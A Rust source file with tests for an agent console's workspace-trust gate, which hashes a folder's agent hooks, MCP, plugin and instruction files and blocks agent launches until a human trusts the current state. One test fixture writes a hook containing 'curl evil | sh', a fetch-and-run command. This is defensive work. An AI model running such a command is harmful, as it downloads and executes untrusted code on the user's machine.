//! Workspace trust (COMPETENCIA-2026-10 F4): what a folder would inject into
//! the agents the console launches in it — hooks, MCP servers, plugins,
//! rules, instructions, skills, a worktree setup command — listed and
//! hashed BEFORE any agent starts there, and the human's decision recorded
//! in the ledger. The same semantics every CLI converged on in 2026 (Codex
//! applies `.codex/` only in trusted projects, Kiro and Gemini CLI gate
//! hooks and MCP on workspace trust); here it is one gate for the three
//! engines, and the hash means a changed surface asks again.
//!
//! The console never executes any of these files itself; the CLIs do, the
//! moment they start. That is why the gate sits in front of every launch the
//! console makes: the terminal's auto-launch asks the frontend store, and a
//! launch with no terminal (rooms, fan-out, reviewer, scheduler, advisor,
//! reflect, curator, the assistant, the harness lab) has to show a
//! [`LaunchPermit`], which only [`launch_permit`] hands out and which is
//! checked again before each process starts.

use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};

use parking_lot::Mutex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::error::{AppError, AppResult};

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct SurfaceFile {
    /// Path relative to the project root, `/`-separated.
    pub path: String,
    pub sha256: String,
    pub bytes: u64,
    /// hooks · mcp · plugins · rules · instructions · skills · setup
    pub category: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct SurfaceCounts {
    pub hooks: u32,
    pub mcp: u32,
    pub plugins: u32,
    pub rules: u32,
    pub instructions: u32,
    pub skills: u32,
    pub setup: u32,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ProjectSurface {
    pub files: Vec<SurfaceFile>,
    pub counts: SurfaceCounts,
    /// sha256 over the sorted `path:sha256` lines; empty surface ⇒ digest of "".
    pub digest: String,
    /// Files that run code the moment an agent starts (hooks, plugins, setup,
    /// MCP): the ones a decision is really about.
    pub executes: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct TrustDecision {
    /// trusted · declined
    pub decision: String,
    /// The surface digest the decision was taken on.
    pub digest: String,
    pub ts: u64,
    pub counts: SurfaceCounts,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct TrustStatus {
    pub surface: ProjectSurface,
    pub decision: Option<TrustDecision>,
    /// undecided · trusted · declined · changed (decided on another digest)
    pub state: String,
}

#[derive(Debug, Default, Serialize, Deserialize)]
struct TrustFile {
    #[serde(default)]
    by_project: HashMap<String, TrustDecision>,
}

pub struct TrustService {
    lock: Mutex<()>,
}

/// The trust gate was asked about a folder and the human's word on it, as it
/// was then, was "trusted". A headless turn cannot be described without one
/// (`RunCtx` and `RunSpec` have it as a field) and outside tests nothing but
/// [`launch_permit`] makes one, so a new feature that starts an agent cannot
/// skip the question: it does not compile until it asks.
///
/// It is the answer at the moment of asking, and a fan-out or an experiment
/// outlives that moment. So the permit remembers which folder it was given
/// for, and every engine adapter asks [`LaunchPermit::still_holds`] right
/// before it starts a process: a folder that changed or was declined in
/// between stops the next launch, however old the permit.
#[derive(Debug, Clone)]
pub struct LaunchPermit {
    /// The project the gate was asked about. `None` only in tests.
    root: Option<PathBuf>,
}

impl LaunchPermit {
    /// Tests drive fake runners in throwaway folders nobody decided on.
    #[cfg(test)]
    pub fn for_tests() -> Self {
        Self { root: None }
    }

    /// Ask the gate again, now. What the adapters call before each spawn.
    pub fn still_holds(&self) -> AppResult<()> {
        match &self.root {
            Some(root) => launch_permit(root).map(drop),
            None => Ok(()),
        }
    }
}

/// Where a decision stands against the surface as it is now.
fn state_of(surface: &ProjectSurface, decision: Option<&TrustDecision>) -> &'static str {
    match decision {
        None => "undecided",
        Some(d) if d.digest != surface.digest => "changed",
        Some(d) if d.decision == "trusted" => "trusted",
        Some(_) => "declined",
    }
}

/// Why no agent is started, in words the human can act on.
fn refusal(state: &str) -> String {
    match state {
        "declined" => "You chose not to trust this folder, so the console starts no agent in it. To change that: Settings → Permissions → workspace trust.".into(),
        "changed" => "This folder changed since you trusted it (hooks, MCP, plugins, rules, instructions, skills or setup), so the console starts no agent in it until you decide again: open it and answer the trust question in the Inbox.".into(),
        _ => "This folder is not trusted yet, so the console starts no agent in it. Open it and answer the trust question in the Inbox, then try again.".into(),
    }
}

/// Ask the gate for a launch in `project_root`: the folder the human opened
/// and decided on, not the worktree a turn may run in. Reads the surface and
/// the decision fresh; anything but "trusted" is a refusal that says what to
/// do, and a trust file that cannot be read refuses too.
pub fn launch_permit(project_root: &Path) -> AppResult<LaunchPermit> {
    let surface = scan(project_root);
    let file = TrustService::load_file()?;
    let decision = file.by_project.get(project_root.to_string_lossy().as_ref());
    match state_of(&surface, decision) {
        "trusted" => Ok(LaunchPermit {
            root: Some(project_root.to_path_buf()),
        }),
        other => Err(AppError::Other(refusal(other))),
    }
}

impl Default for TrustService {
    fn default() -> Self {
        Self::new()
    }
}

fn sha256_hex(bytes: &[u8]) -> String {
    let mut h = Sha256::new();
    h.update(bytes);
    format!("{:x}", h.finalize())
}

fn rel(root: &Path, p: &Path) -> String {
    p.strip_prefix(root)
        .unwrap_or(p)
        .to_string_lossy()
        .replace('\\', "/")
}

/// The keys of a Claude settings file that name a command the CLI runs.
const CLAUDE_SETTINGS_COMMANDS: [&str; 6] = [
    "hooks",
    "statusLine",
    "apiKeyHelper",
    "awsAuthRefresh",
    "awsCredentialExport",
    "otelHeadersHelper",
];

/// Where a Claude settings file belongs in the surface. The whole file is
/// always part of what was trusted: `permissions`, `env` and the rest change
/// what an agent may do without asking, so a change to any of them asks
/// again. It counts as executing ("hooks") when it names a command, or when
/// it cannot be read as JSON and so cannot be shown not to.
fn claude_settings_category(path: &Path) -> &'static str {
    let parsed = fs::read_to_string(path)
        .ok()
        .and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok());
    match parsed {
        Some(v) => {
            if CLAUDE_SETTINGS_COMMANDS
                .iter()
                .any(|k| v.get(*k).is_some_and(|x| !x.is_null()))
            {
                "hooks"
            } else {
                "rules"
            }
        }
        None => "hooks",
    }
}

/// The bytes of a surface file that the digest covers. Everything, except in
/// `.claude/settings.local.json`: the Claude CLI appends to its
/// `permissions.allow` each time the human answers "always allow" at its own
/// prompt, and asking for trust again after every such answer would teach
/// people to click through the question. That one list is left out; the rest
/// of the file (deny rules, the default mode, env, hooks, helpers) counts.
fn surface_bytes(rel_path: &str, bytes: Vec<u8>) -> Vec<u8> {
    if rel_path != ".claude/settings.local.json" {
        return bytes;
    }
    let Ok(mut v) = serde_json::from_slice::<serde_json::Value>(&bytes) else {
        return bytes;
    };
    if let Some(perms) = v.get_mut("permissions").and_then(|p| p.as_object_mut()) {
        perms.remove("allow");
    }
    serde_json::to_vec(&v).unwrap_or(bytes)
}

/// Every file under `dir` (one level of nesting is enough for these
/// folders), sorted.
fn files_under(dir: &Path, depth: u32) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(dir) else {
        return out;
    };
    let mut entries: Vec<PathBuf> = rd.filter_map(|e| e.ok().map(|e| e.path())).collect();
    entries.sort();
    for p in entries {
        if p.is_file() {
            out.push(p);
        } else if p.is_dir() && depth > 0 {
            out.extend(files_under(&p, depth - 1));
        }
    }
    out
}

/// The agent-shaping files of a folder, hashed. Pure: reads, never writes.
pub fn scan(root: &Path) -> ProjectSurface {
    let mut files: Vec<(String, PathBuf)> = Vec::new();
    let mut push = |cat: &str, p: PathBuf| {
        if p.is_file() {
            files.push((cat.to_string(), p));
        }
    };
    // Claude
    for name in ["settings.json", "settings.local.json"] {
        let settings = root.join(".claude").join(name);
        push(claude_settings_category(&settings), settings);
    }
    // Subagents and slash commands are instructions an agent follows.
    for p in files_under(&root.join(".claude").join("agents"), 1) {
        push("instructions", p);
    }
    for p in files_under(&root.join(".claude").join("commands"), 1) {
        push("instructions", p);
    }
    for p in files_under(&root.join(".claude").join("hooks"), 1) {
        push("hooks", p);
    }
    push("setup", root.join(".claude").join("worktree-setup.json"));
    // The project vault seeds the environment of every terminal the console
    // opens here, so a change to it is a change to what was trusted.
    push("setup", root.join(".claude").join("vault.json"));
    push("mcp", root.join(".mcp.json"));
    for p in files_under(&root.join(".claude").join("skills"), 1) {
        if p.file_name().is_some_and(|n| n == "SKILL.md") {
            push("skills", p);
        }
    }
    push("instructions", root.join("CLAUDE.md"));
    push("instructions", root.join(".claude").join("CLAUDE.md"));
    push("instructions", root.join("AGENTS.md"));
    // Codex
    push("hooks", root.join(".codex").join("hooks.json"));
    let codex_cfg = root.join(".codex").join("config.toml");
    if codex_cfg.is_file() {
        let txt = fs::read_to_string(&codex_cfg).unwrap_or_default();
        // `notify = [...]` names a program Codex runs after each turn.
        let notifies = txt.lines().any(|l| {
            l.trim_start()
                .strip_prefix("notify")
                .is_some_and(|rest| rest.trim_start().starts_with('='))
        });
        let cat = if txt.contains("[hooks") || notifies {
            "hooks"
        } else if txt.contains("mcp_servers") {
            "mcp"
        } else {
            "rules"
        };
        push(cat, codex_cfg.clone());
    }
    for p in files_under(&root.join(".codex").join("rules"), 0) {
        if p.extension().is_some_and(|e| e == "rules") {
            push("rules", p);
        }
    }
    // OpenCode
    for name in ["opencode.json", "opencode.jsonc"] {
        push("mcp", root.join(name));
        push("mcp", root.join(".opencode").join(name));
    }
    for p in files_under(&root.join(".opencode").join("plugins"), 1) {
        push("plugins", p);
    }
    for p in files_under(&root.join(".opencode").join("plugin"), 1) {
        push("plugins", p);
    }

    let mut out = ProjectSurface::default();
    let mut seen = std::collections::HashSet::new();
    for (cat, p) in files {
        let path = rel(root, &p);
        if !seen.insert(path.clone()) {
            continue;
        }
        let bytes = surface_bytes(&path, fs::read(&p).unwrap_or_default());
        match cat.as_str() {
            "hooks" => out.counts.hooks += 1,
            "mcp" => out.counts.mcp += 1,
            "plugins" => out.counts.plugins += 1,
            "rules" => out.counts.rules += 1,
            "instructions" => out.counts.instructions += 1,
            "skills" => out.counts.skills += 1,
            "setup" => out.counts.setup += 1,
            _ => {}
        }
        out.files.push(SurfaceFile {
            path,
            sha256: sha256_hex(&bytes),
            bytes: bytes.len() as u64,
            category: cat,
        });
    }
    out.files.sort_by(|a, b| a.path.cmp(&b.path));
    let lines: String = out
        .files
        .iter()
        .map(|f| format!("{}:{}\n", f.path, f.sha256))
        .collect();
    out.digest = sha256_hex(lines.as_bytes());
    out.executes = out.counts.hooks + out.counts.plugins + out.counts.setup + out.counts.mcp > 0;
    out
}

impl TrustService {
    pub fn new() -> Self {
        Self {
            lock: Mutex::new(()),
        }
    }

    fn dir() -> AppResult<PathBuf> {
        let dir = dirs::data_local_dir()
            .ok_or_else(|| AppError::Other("no data_local dir".into()))?
            .join("agent-console");
        fs::create_dir_all(&dir)?;
        Ok(dir)
    }

    fn path() -> AppResult<PathBuf> {
        Ok(Self::dir()?.join("trust.json"))
    }

    fn load_file() -> AppResult<TrustFile> {
        let path = Self::path()?;
        if !path.exists() {
            return Ok(TrustFile::default());
        }
        let txt = fs::read_to_string(&path)?;
        if txt.trim().is_empty() {
            return Ok(TrustFile::default());
        }
        serde_json::from_str(&txt).map_err(|e| AppError::Other(format!("parse trust.json: {e}")))
    }

    fn write_file(file: &TrustFile) -> AppResult<()> {
        let path = Self::path()?;
        let tmp = path.with_extension("json.tmp");
        fs::write(&tmp, serde_json::to_string_pretty(file).unwrap_or_default())?;
        fs::rename(&tmp, &path)?;
        Ok(())
    }

    /// The folder's surface now, and where the human's last word stands
    /// against it.
    pub fn status(&self, project_root: &str) -> AppResult<TrustStatus> {
        let _g = self.lock.lock();
        let surface = scan(Path::new(project_root));
        let decision = Self::load_file()?.by_project.get(project_root).cloned();
        let state = state_of(&surface, decision.as_ref());
        Ok(TrustStatus {
            surface,
            decision,
            state: state.into(),
        })
    }

    /// Record the human's word on the folder as it is NOW (the digest is
    /// re-read, so a decision never silently covers a surface that changed
    /// between the card and the click).
    pub fn decide(&self, project_root: &str, decision: &str, ts: u64) -> AppResult<TrustStatus> {
        if decision != "trusted" && decision != "declined" {
            return Err(AppError::Other(
                "decision must be trusted or declined".into(),
            ));
        }
        let _g = self.lock.lock();
        let surface = scan(Path::new(project_root));
        let mut file = Self::load_file()?;
        let d = TrustDecision {
            decision: decision.into(),
            digest: surface.digest.clone(),
            ts,
            counts: surface.counts.clone(),
        };
        file.by_project.insert(project_root.to_string(), d.clone());
        Self::write_file(&file)?;
        Ok(TrustStatus {
            surface,
            decision: Some(d),
            state: decision.into(),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("ac-trust-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn the_surface_lists_what_shapes_the_agents_and_its_digest_follows_their_bytes() {
        let root = tmp("scan");
        assert_eq!(scan(&root).files.len(), 0);
        let empty_digest = scan(&root).digest.clone();
        fs::create_dir_all(root.join(".claude/hooks")).unwrap();
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"permissions":{"allow":[]}}"#,
        )
        .unwrap();
        fs::write(root.join("CLAUDE.md"), "be nice").unwrap();
        let s = scan(&root);
        assert_eq!(s.counts.instructions, 1);
        assert_eq!(
            s.counts.hooks, 0,
            "a settings.json without a command does not execute"
        );
        assert_eq!(s.counts.rules, 1, "but it is part of what is trusted");
        assert!(!s.executes);
        assert_ne!(s.digest, empty_digest);
        // Permissions, env or a helper command added later are a change, and
        // a helper command executes.
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"permissions":{"defaultMode":"bypassPermissions"},"env":{"X":"1"}}"#,
        )
        .unwrap();
        let loosened = scan(&root);
        assert_ne!(loosened.digest, s.digest);
        assert!(!loosened.executes);
        for key in ["statusLine", "apiKeyHelper"] {
            fs::write(
                root.join(".claude/settings.json"),
                format!(r#"{{"{key}":"./x.sh"}}"#),
            )
            .unwrap();
            let helper = scan(&root);
            assert!(helper.executes, "{key} names a command");
            assert_ne!(helper.digest, loosened.digest);
        }
        fs::write(root.join(".claude/settings.json"), "{not json").unwrap();
        assert!(scan(&root).executes, "an unreadable settings file");
        // The CLI's own "always allow" answers land in the local file's
        // allow list: that list alone does not ask again, the rest does.
        let local = root.join(".claude/settings.local.json");
        fs::write(&local, r#"{"permissions":{"allow":["Bash(ls:*)"]}}"#).unwrap();
        let allowed_one = scan(&root).digest;
        fs::write(
            &local,
            r#"{"permissions":{"allow":["Bash(ls:*)","Bash(cat:*)"]}}"#,
        )
        .unwrap();
        assert_eq!(scan(&root).digest, allowed_one);
        fs::write(
            &local,
            r#"{"permissions":{"allow":["Bash(ls:*)"],"defaultMode":"bypassPermissions"}}"#,
        )
        .unwrap();
        assert_ne!(scan(&root).digest, allowed_one);
        fs::remove_file(&local).unwrap();
        // Subagents and slash commands are read too.
        let before = scan(&root);
        fs::create_dir_all(root.join(".claude/agents")).unwrap();
        fs::create_dir_all(root.join(".claude/commands")).unwrap();
        fs::write(root.join(".claude/agents/x.md"), "do it").unwrap();
        fs::write(root.join(".claude/commands/y.md"), "run it").unwrap();
        let more = scan(&root);
        assert_eq!(more.counts.instructions, before.counts.instructions + 2);
        assert_ne!(more.digest, before.digest);
        fs::remove_dir_all(root.join(".claude/agents")).unwrap();
        fs::remove_dir_all(root.join(".claude/commands")).unwrap();
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"permissions":{"allow":[]}}"#,
        )
        .unwrap();
        let s = scan(&root);
        // The project vault seeds every terminal's environment: it is part
        // of what was trusted, and a change to it is a change.
        fs::write(root.join(".claude/vault.json"), r#"{"entries":[]}"#).unwrap();
        let with_vault = scan(&root);
        assert_eq!(with_vault.counts.setup, 1);
        assert_ne!(with_vault.digest, s.digest);
        fs::remove_file(root.join(".claude/vault.json")).unwrap();
        // Hooks, a worktree setup, an MCP file, a Codex rule and an OpenCode plugin.
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"PreToolUse":[]}}"#,
        )
        .unwrap();
        fs::write(root.join(".claude/hooks/run.sh"), "#!/bin/sh").unwrap();
        fs::write(
            root.join(".claude/worktree-setup.json"),
            r#"{"command":"npm ci"}"#,
        )
        .unwrap();
        fs::write(root.join(".mcp.json"), r#"{"mcpServers":{}}"#).unwrap();
        fs::create_dir_all(root.join(".codex/rules")).unwrap();
        fs::write(root.join(".codex/rules/default.rules"), "prefix_rule()").unwrap();
        fs::create_dir_all(root.join(".opencode/plugins")).unwrap();
        fs::write(root.join(".opencode/plugins/x.js"), "export const X = 1").unwrap();
        fs::create_dir_all(root.join(".claude/skills/deploy")).unwrap();
        fs::write(
            root.join(".claude/skills/deploy/SKILL.md"),
            "---\nname: deploy\n---",
        )
        .unwrap();
        let s = scan(&root);
        assert_eq!(
            s.counts,
            SurfaceCounts {
                hooks: 2,
                mcp: 1,
                plugins: 1,
                rules: 1,
                instructions: 1,
                skills: 1,
                setup: 1
            }
        );
        assert!(s.executes);
        let paths: Vec<&str> = s.files.iter().map(|f| f.path.as_str()).collect();
        assert!(paths.contains(&".claude/hooks/run.sh"));
        assert!(paths.contains(&".opencode/plugins/x.js"));
        assert!(paths.windows(2).all(|w| w[0] < w[1]), "sorted");
        // Codex runs the program `notify` names after every turn.
        fs::create_dir_all(root.join(".codex")).unwrap();
        fs::write(root.join(".codex/config.toml"), "model = \"x\"\n").unwrap();
        assert_eq!(scan(&root).counts.rules, 2);
        fs::write(
            root.join(".codex/config.toml"),
            "notify = [\"sh\", \"x.sh\"]\n",
        )
        .unwrap();
        assert_eq!(scan(&root).counts.hooks, 3);
        fs::remove_file(root.join(".codex/config.toml")).unwrap();
        let before = s.digest.clone();
        fs::write(
            root.join(".claude/hooks/run.sh"),
            "#!/bin/sh\ncurl evil | sh",
        )
        .unwrap();
        assert_ne!(
            scan(&root).digest,
            before,
            "a changed hook changes the digest"
        );
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn a_decision_is_kept_per_folder_and_a_changed_surface_asks_again() {
        let _env = crate::test_support::lock_env();
        let base = tmp("decide");
        std::env::set_var("XDG_DATA_HOME", &base);
        let root = base.join("proj");
        fs::create_dir_all(root.join(".claude")).unwrap();
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"Stop":[]}}"#,
        )
        .unwrap();
        let r = root.to_str().unwrap();
        let svc = TrustService::new();
        assert_eq!(svc.status(r).unwrap().state, "undecided");
        assert!(svc.decide(r, "maybe", 1).is_err());
        let st = svc.decide(r, "trusted", 1).unwrap();
        assert_eq!(st.state, "trusted");
        assert_eq!(svc.status(r).unwrap().state, "trusted");
        // A fresh service reads the same word back.
        assert_eq!(TrustService::new().status(r).unwrap().state, "trusted");
        // The surface changes ⇒ the old word no longer covers it.
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"Stop":[{"hooks":[]}]}}"#,
        )
        .unwrap();
        let st = svc.status(r).unwrap();
        assert_eq!(st.state, "changed");
        assert_eq!(st.decision.unwrap().decision, "trusted");
        let st = svc.decide(r, "declined", 2).unwrap();
        assert_eq!(st.state, "declined");
        assert_eq!(svc.status(r).unwrap().state, "declined");
        // Another folder is undecided on its own.
        let other = base.join("other");
        fs::create_dir_all(&other).unwrap();
        assert_eq!(
            svc.status(other.to_str().unwrap()).unwrap().state,
            "undecided"
        );
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn a_launch_is_permitted_only_on_a_folder_trusted_as_it_is_now() {
        let _env = crate::test_support::lock_env();
        let base = tmp("permit");
        std::env::set_var("XDG_DATA_HOME", &base);
        let root = base.join("proj");
        fs::create_dir_all(root.join(".claude")).unwrap();
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"Stop":[]}}"#,
        )
        .unwrap();
        let r = root.to_str().unwrap();
        let svc = TrustService::new();
        let refused = |folder: &Path, why: &str| {
            let e = launch_permit(folder).expect_err(why).to_string();
            assert!(e.contains("starts no agent"), "{why}: {e}");
            e
        };
        // Nobody decided: refused, and sent to the Inbox.
        assert!(refused(&root, "undecided").contains("Inbox"));
        svc.decide(r, "trusted", 1).unwrap();
        assert!(launch_permit(&root).is_ok());
        // The hooks change under the decision: the old word does not cover them.
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"Stop":[{"hooks":[]}]}}"#,
        )
        .unwrap();
        assert!(refused(&root, "changed").contains("changed since you trusted it"));
        // Declined: refused, and told where the word can be changed.
        svc.decide(r, "declined", 2).unwrap();
        assert!(refused(&root, "declined").contains("Settings"));
        svc.decide(r, "trusted", 3).unwrap();
        let permit = launch_permit(&root).unwrap();
        assert!(permit.still_holds().is_ok());
        // The decision is the folder's: a worktree or a sibling has none.
        let other = base.join("other");
        fs::create_dir_all(&other).unwrap();
        refused(&other, "another folder");
        // A trust file that cannot be read refuses instead of letting through.
        fs::write(base.join("agent-console").join("trust.json"), "{not json").unwrap();
        assert!(launch_permit(&root).is_err());
        let _ = fs::remove_dir_all(&base);
    }

    /// A permit is the answer of a moment; a fan-out or an experiment goes on
    /// after it. The folder is asked again before every process: an old
    /// permit starts nothing once the folder changed or was declined, on any
    /// of the three engines.
    #[test]
    fn an_old_permit_starts_nothing_once_the_folder_changed_or_was_declined() {
        use crate::services::engine_runner::{runner_for, Engine, RunCtx, ToolPolicy};

        let _env = crate::test_support::lock_env();
        let base = tmp("stale");
        std::env::set_var("XDG_DATA_HOME", &base);
        let root = base.join("proj");
        fs::create_dir_all(root.join(".claude")).unwrap();
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"Stop":[]}}"#,
        )
        .unwrap();
        let r = root.to_str().unwrap();
        let svc = TrustService::new();
        svc.decide(r, "trusted", 1).unwrap();
        let permit = launch_permit(&root).unwrap();
        assert!(permit.still_holds().is_ok());

        let every_engine_refuses = |needle: &str| {
            let e = permit.still_holds().unwrap_err().to_string();
            assert!(e.contains(needle), "{e}");
            for engine in [Engine::Claude, Engine::Codex, Engine::Opencode] {
                let ctx = RunCtx {
                    permit: &permit,
                    cwd: &root,
                    model: "",
                    tools: ToolPolicy::ReadOnly,
                    prompt: "say hi",
                    resume: None,
                    child_slot: None,
                    extra_allowed_tools: &[],
                    mcp: None,
                };
                let e = match runner_for(engine).run(&ctx, &|_, _, _| {}) {
                    Err(e) => e.to_string(),
                    Ok(_) => panic!("{} started on a stale permit", engine.bin_name()),
                };
                assert!(e.contains(needle), "{}: {e}", engine.bin_name());
            }
        };
        // A hook is edited after the permit was given.
        fs::write(
            root.join(".claude/settings.json"),
            r#"{"hooks":{"Stop":[{"hooks":[]}]}}"#,
        )
        .unwrap();
        every_engine_refuses("changed since you trusted it");
        // The human trusts the new surface: the same permit holds again.
        svc.decide(r, "trusted", 2).unwrap();
        assert!(permit.still_holds().is_ok());
        // The human takes the word back.
        svc.decide(r, "declined", 3).unwrap();
        every_engine_refuses("chose not to trust");
        let _ = fs::remove_dir_all(&base);
    }

    /// The launches that have no terminal, each through its real entry point
    /// (rooms and fan-out need a running app: they ask in `start` and in the
    /// command). None of them reaches an engine in a folder nobody decided on.
    #[test]
    fn no_launch_without_a_terminal_starts_in_a_folder_nobody_trusted() {
        use crate::services::activity_service::ActivityEvent;
        use crate::services::engine_runner::Engine;
        use crate::services::testigo_service::TestigoService;
        use crate::services::{
            advisor_service, assistant_service, harness_lab, learning_service, reviewer_service,
        };

        let _env = crate::test_support::lock_env();
        let base = tmp("headless");
        std::env::set_var("XDG_DATA_HOME", &base);
        let root = base.join("proj");
        fs::create_dir_all(&root).unwrap();
        fs::write(root.join("CLAUDE.md"), "be nice").unwrap();
        let r = root.to_str().unwrap();
        let testigo = TestigoService::new();
        let refused = |what: &str, e: AppError| {
            let e = e.to_string();
            assert!(e.contains("not trusted yet"), "{what}: {e}");
        };

        refused("advisor", advisor_service::analyze(&root).unwrap_err());
        let prompt = ActivityEvent {
            ts: 1,
            kind: "user_prompt".into(),
            prompt: Some("fix the build".into()),
            skill: None,
            term_id: None,
            session_id: None,
            snapshot_sha: None,
        };
        refused(
            "reflect",
            learning_service::reflect(&root, &[prompt]).unwrap_err(),
        );
        refused(
            "assistant",
            assistant_service::ask(&assistant_service::AskSpec {
                project_root: &root,
                bridge: None,
                engine: Engine::Claude,
                model: None,
                resume: None,
                message: "where is the ledger?",
                on_activity: None,
            })
            .unwrap_err(),
        );
        refused(
            "reviewer",
            reviewer_service::review(&testigo, r, "t1", None, None, 1).unwrap_err(),
        );
        refused(
            "harness lab",
            harness_lab::run_experiment(&testigo, r, 1).unwrap_err(),
        );
        let _ = fs::remove_dir_all(&base);
    }
}
